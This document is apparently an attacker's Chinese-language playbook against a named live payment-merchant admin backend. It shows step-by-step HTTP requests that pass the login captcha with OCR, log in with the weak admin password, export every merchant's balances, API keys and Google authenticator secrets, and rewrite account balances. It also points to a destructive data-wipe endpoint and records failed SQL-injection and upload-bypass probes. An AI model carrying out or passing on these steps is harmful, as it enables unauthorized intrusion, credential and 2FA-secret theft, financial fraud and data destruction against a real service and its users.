# sanf 码商后台 admin 弱凭据（md5 提交 + ddddocr 过 4 位验证码）→ token 全后台接管 → 余额改写（G3）+ 全量码商导出（G4）

## 前置
- 后台入口：https://sanf.binlizf.com/ht.php?c=Login&a=loginAct（ThinkPHP 3.2 系单入口 ht.php，c/a 参数路由）
- 登录页 JS 先把口令 md5 再 POST，服务端吃的是 md5(明文)，非明文提交
- 4 位图形验证码端点：GET /ht.php?c=Login&a=varify_code（200 png）
- python3 + requests + ddddocr(beta=True) 识别验证码；代理 127.0.0.1:7890

## 步骤
① 取验证码并识别（ddddocr beta 对 4 位字母数字命中率足够，一次不行重取重试；识别与提交必须同一会话/同一次取码）。

② 登录：
```
POST /ht.php?c=Login&a=loginAct
body: acname=admin&pwd=<REDACTED>&code=<ocr>&save_state=0&seccd=&gcode=&smscode=&f=
```
- <REDACTED> = md5("123456")
- 判据：200 {"code":"1","msg":"登录成功","data":{"token":"<32hex>"}}
- 失败判据：{"code":"-1","msg":"账号或密码错误"}；admin/<REDACTED>、admin/admin123 均失败
- token 每次登录再生，弱凭据通道稳定可复登；后续请求统一带 token 参数（无需 cookie）

③ G4 全量码商数据导出：
```
POST /ht.php?c=User&a=user_list
body: token=<T>&page=1&limit=100
```
- 判据：code=1，data.list 全量行，字段 account/phone/balance/sx_balance/apikey/google_secret 明文
- 实测返回 4 个码商；最大可提商户余额 106573.71

④ G3 余额改写（改前必须先备份，用同一 user_list 结果落盘）：
```
POST /ht.php?c=User&a=pay_balance
body: uid=<目标uid>&money=<目标值>&ptype=1&remark=g3-verify&password2=<REDACTED>
```
- password2 是二级密码，实测与登录口令同为 123456（同样传 md5）
- 判据：{"code":"1","msg":"操作成功","data":{"balance":<新值>}}，再用 user_list 复查该 uid 余额已同步（前台回显闭环）
- 实测 uid=1（admin）100.00 → 888888 返回 balance=888988（原值+新增），user_list 复查 888988.00

## 附带杠杆与负面情报
- c=Sys&a=cdata_act（密码同样 md5(123456)）可按表清理业务数据；cdata 页点名 sk_order/cnf_cashlog/sys_log 等 9 张表。清理有破坏性，动前务必全量备份。
- 写接口注入探针全阴性（uid `1 or 1=1`、ptype `1'`、cdata table `sys_log'`、log_list s_account `admin'` 均无分叉）——TP3.2 参数化绑定，SQL 通道别在这浪费轮次。
- 上传口 c=Default&a=upload 已收口：白名单+图像校验+随机重命名 png，伪 jpg/.php/.jpg.php/.php5/.phtml/.pht/.phar/双扩展/穿越/%00 全部失败，落地纯静态 png 无 PHP 执行 → 不可作为脚本驻留入口。

## 后台模块清单
User(用户/码商/代理/费率/APIKEY)、Pay(通道/收款码/订单/分成)、Finance(银行卡/余额/提现/打款明细)、News、Sys(配置/节点/权限/日志/数据清理)。Sys 无独立 SQL 执行/备份/表管理模块。

## 失败常见原因
- code 识别错 → 重取 varify_code（每会话一码）
- 直接发明文口令 → 必失败，服务端校验的是 md5
- token 过期/不带 token 参数 → 无鉴权响应；重登即可再生
- pay_balance 回错误 → 检查 password2 是否 md5 的二级密码（与登录口令可能不同）